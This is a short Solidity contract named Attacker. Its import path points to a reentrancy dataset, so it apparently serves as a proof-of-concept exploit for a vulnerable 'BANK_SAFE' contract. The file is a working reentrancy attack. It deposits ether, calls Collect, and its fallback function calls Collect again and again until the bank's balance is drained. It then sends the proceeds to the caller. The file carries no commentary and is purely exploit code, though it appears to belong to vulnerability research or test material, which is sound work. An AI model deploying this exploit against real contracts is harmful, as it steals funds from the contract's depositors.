pragma solidity ^0.4.24;

import "../dataset/reentrancy/0x561eac93c92360949ab1f1403323e6db345cbf31.sol";

contract Attacker
{
    BANK_SAFE public bank;
    uint public amount;

    function Attacker(address _bank) public {
        bank = BANK_SAFE(_bank);
    }

    function attack() public payable {
        amount = msg.value;
        bank.Deposit.value(msg.value)();
        bank.Collect(amount);
    }

    function collect() public {
        msg.sender.transfer(address(this).balance);
    }

    function() public payable {
        if (address(bank).balance >= amount) {
            bank.Collect(amount);
        }
    }
}
